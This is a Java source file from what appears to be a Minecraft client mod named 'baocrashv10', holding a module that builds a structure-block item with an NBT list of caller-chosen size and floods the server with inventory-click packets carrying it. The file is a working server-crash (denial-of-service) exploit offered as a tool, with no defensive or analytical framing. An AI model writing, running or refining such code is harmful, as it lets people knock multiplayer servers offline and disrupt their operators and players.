package com.baosmp.baocrashv10.modules;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.item.ItemStack; import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound; import net.minecraft.nbt.NbtList;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.component.DataComponentTypes; import net.minecraft.component.type.NbtComponent;
import com.baosmp.baocrashv10.helpers.PacketHelper;
public class Void1 {
    public static void send(int packets, int size) {
        NbtCompound tag = new NbtCompound(); NbtList el = new NbtList();
        for (int i = 0; i < size; i++) el.add(new NbtCompound());
        NbtCompound bet = new NbtCompound(); bet.put("CustomElements", el); tag.put("BlockEntityTag", bet);
        ItemStack stack = new ItemStack(Items.STRUCTURE_BLOCK);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(tag));
        for (int i = 0; i < packets; i++) PacketHelper.send(new ClickSlotC2SPacket(0, 0, 1, 1, SlotActionType.PICKUP, stack, Int2ObjectMaps.emptyMap()));
    }
}